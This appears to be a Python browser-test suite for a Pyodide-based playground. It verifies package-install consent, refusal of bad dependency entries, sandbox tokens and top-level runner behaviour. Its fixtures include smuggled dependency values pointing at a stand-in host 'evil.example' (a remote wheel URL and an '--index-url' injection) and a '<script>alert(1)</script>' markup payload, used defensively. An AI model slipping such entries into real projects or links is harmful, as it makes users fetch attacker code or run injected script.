"""The playground's package installs and its sandbox, in Chromium and Firefox, on the built site.

The claims worth a browser are about requests and origins, which no unit test sees: a link
that declares packages fetches nothing until the reader agrees; a refused entry fetches
nothing at all, from PyPI or from the host it names; the runner opened as a page of its own
runs nothing; and the frame's sandbox is exactly the one the page's comments promise.

Marked slow and browser: it builds the site and boots Pyodide several times per engine, and
the install scenario downloads a package from PyPI.
"""

from __future__ import annotations

import re
import shutil
import subprocess
from pathlib import Path
from typing import Any, Final

import pytest
from tests.browser_engines import engines

from playground_runner import share
from textual_wasm import node
from textual_wasm.bundler import background_server

pytestmark = [pytest.mark.slow, pytest.mark.browser]

ROOT: Final[Path] = Path(__file__).resolve().parent.parent
PLAYGROUND: Final[Path] = ROOT / "playground"
HARNESS_DIR: Final[Path] = Path(__file__).parent / "harness"

SANDBOX: Final[str] = "allow-scripts allow-popups allow-downloads"
"""The runner frame's tokens, exactly: never `allow-same-origin`."""

PYPI_HOSTS: Final[frozenset[str]] = frozenset({"pypi.org", "files.pythonhosted.org"})

APP: Final[str] = """
from textual.app import App
from textual.widgets import Static


class Shown(App[None]):
    def compose(self):
        yield Static({text})
"""


def _program(dependencies: list[str], text: str, *, prelude: str = "") -> str:
    block = ""
    if dependencies:
        listed = ", ".join(f"'{entry}'" for entry in dependencies)
        block = f"# /// script\n# dependencies = [{listed}]\n# ///\n"
    return block + prelude + APP.format(text=text)


LINKS: Final[dict[str, dict[str, str]]] = {
    "install": {
        "fragment": share.encode(
            _program(
                ["humanize==4.12.3"],
                '"HUMANIZE " + humanize.intcomma(1234567)',
                prelude="import humanize\n",
            )
        ),
        "expect": "HUMANIZE 1,234,567",
    },
    "plain": {
        "fragment": share.encode(_program([], '"NO PACKAGES"')),
        "expect": "NO PACKAGES",
    },
    "url": {
        "fragment": share.encode(
            _program(
                ["humanize", "x @ https://evil.example/x-1.0-py3-none-any.whl"],
                '"SHOULD NOT RUN"',
            )
        ),
        "expect": "names a URL",
    },
    "index": {
        "fragment": share.encode(
            _program(["--index-url https://evil.example/simple humanize"], '"SHOULD NOT RUN"')
        ),
        "expect": "could not be installed",
    },
    "unknown": {
        "fragment": share.encode(_program(["textual-wasm-no-such-package==1.0"], '"X"')),
        "expect": "textual-wasm-no-such-package",
    },
    "markup": {
        "fragment": share.encode(_program(["[bold]x[/bold]<script>alert(1)</script>"], '"X"')),
        "expect": "could not be installed",
    },
}

TOP_LEVEL: Final[str] = share.encode(
    "import js\njs.document.title = 'RAN'\n" + APP.format(text='"RAN"')
)
"""Retitles the page if it runs at all, which is how running it top-level would show."""


@pytest.fixture(scope="module")
def site() -> Path:
    """The playground as it deploys: runner build plus Vite build."""
    pnpm = shutil.which("pnpm")
    if pnpm is None:
        pytest.skip("pnpm is not installed")
    subprocess.run([pnpm, "--dir", str(PLAYGROUND), "build"], check=True, capture_output=True)  # noqa: S603
    return PLAYGROUND / "dist"


@pytest.fixture(scope="module", params=engines())
def observed(request: pytest.FixtureRequest, site: Path) -> dict[str, Any]:
    available = node.availability([node.PLAYWRIGHT_PACKAGE])
    if not available.available or available.node is None or available.resolve_from is None:
        pytest.skip(f"{available.reason} {node.BROWSER_HINT}")
    with background_server(site) as url:
        result = node.run_harness(
            "playground-packages.mjs",
            {
                "resolveFrom": str(available.resolve_from),
                "url": url,
                "engine": request.param,
                "links": LINKS,
                "topLevel": TOP_LEVEL,
            },
            node=available.node,
            directory=HARNESS_DIR,
            timeout=1800,
        )
    assert result.ok, result.stderr
    return result.payload


def _screen(record: dict[str, Any]) -> str:
    return "\n".join(record["screen"])


def test_a_link_with_packages_asks_and_lists_them(observed: dict[str, Any]) -> None:
    record = observed["install"]
    assert record["asked"]
    assert record["listed"] == ["humanize==4.12.3"]
    assert record["pypiLinks"] == ["https://pypi.org/project/humanize/"]


def test_nothing_is_fetched_from_pypi_before_the_reader_agrees(observed: dict[str, Any]) -> None:
    """Not even the runner's own packages: the frame is not started until the click."""
    assert not PYPI_HOSTS & set(observed["install"]["beforeClick"])


def test_the_install_contacts_only_pypi_and_the_pyodide_cdn(observed: dict[str, Any]) -> None:
    hosts = set(observed["install"]["hosts"])
    local = {host for host in hosts if host.startswith("127.0.0.1:")}
    assert hosts - local <= PYPI_HOSTS | {"cdn.jsdelivr.net"}


def test_after_agreeing_the_package_is_installed_and_imported(observed: dict[str, Any]) -> None:
    assert "HUMANIZE 1,234,567" in _screen(observed["install"])


def test_a_link_without_packages_runs_without_asking(observed: dict[str, Any]) -> None:
    record = observed["plain"]
    assert not record["asked"]
    assert "NO PACKAGES" in _screen(record)


@pytest.mark.parametrize("scenario", ["url", "index"])
def test_a_refused_entry_fetches_nothing(observed: dict[str, Any], scenario: str) -> None:
    """Nothing for any entry of the program, the valid `humanize` beside the bad one
    included. The runner's own boot still installs Textual from PyPI, so PyPI is
    contacted; what must not appear is a request for something the link named."""
    record = observed[scenario]
    assert "could not be installed" in _screen(record)
    assert "SHOULD NOT RUN" not in _screen(record)
    assert "evil.example" not in record["hosts"]
    assert [url for url in record["urls"] if "humanize" in url] == []


def test_names_from_a_link_are_shown_as_text(observed: dict[str, Any]) -> None:
    record = observed["markup"]
    assert record["listed"] == ["[bold]x[/bold]<script>alert(1)</script>"]
    assert record["scriptElements"] == 0
    assert "[bold]x[/bold]" in _screen(record)


def test_the_runner_frame_has_exactly_the_promised_sandbox(observed: dict[str, Any]) -> None:
    for name in LINKS:
        assert observed[name]["sandbox"] == SANDBOX


def test_the_runner_opened_on_its_own_runs_nothing(observed: dict[str, Any]) -> None:
    record = observed["topLevel"]
    assert "Open this program in the playground" in _screen(record)
    assert record["title"] != "RAN"


def test_the_panel_pins_a_package_into_the_program(observed: dict[str, Any]) -> None:
    record = observed["added"]
    (entry,) = record["listed"]
    assert re.fullmatch(r"humanize==\d+(\.\d+)+", entry)
    assert record["editor"].startswith(f'# /// script\n# dependencies = [ "{entry}" ]\n# ///')


def test_a_program_typed_here_runs_without_asking(observed: dict[str, Any]) -> None:
    assert not observed["added"]["asked"]


def test_a_package_that_does_not_exist_fails_naming_it(observed: dict[str, Any]) -> None:
    screen = _screen(observed["unknown"])
    assert "could not be installed" in screen
    assert "textual-wasm-no-such-package" in screen


def test_a_link_saved_as_the_draft_still_asks(observed: dict[str, Any]) -> None:
    record = observed["draft"]
    assert record["asked"]
    assert not PYPI_HOSTS & set(record["hosts"])
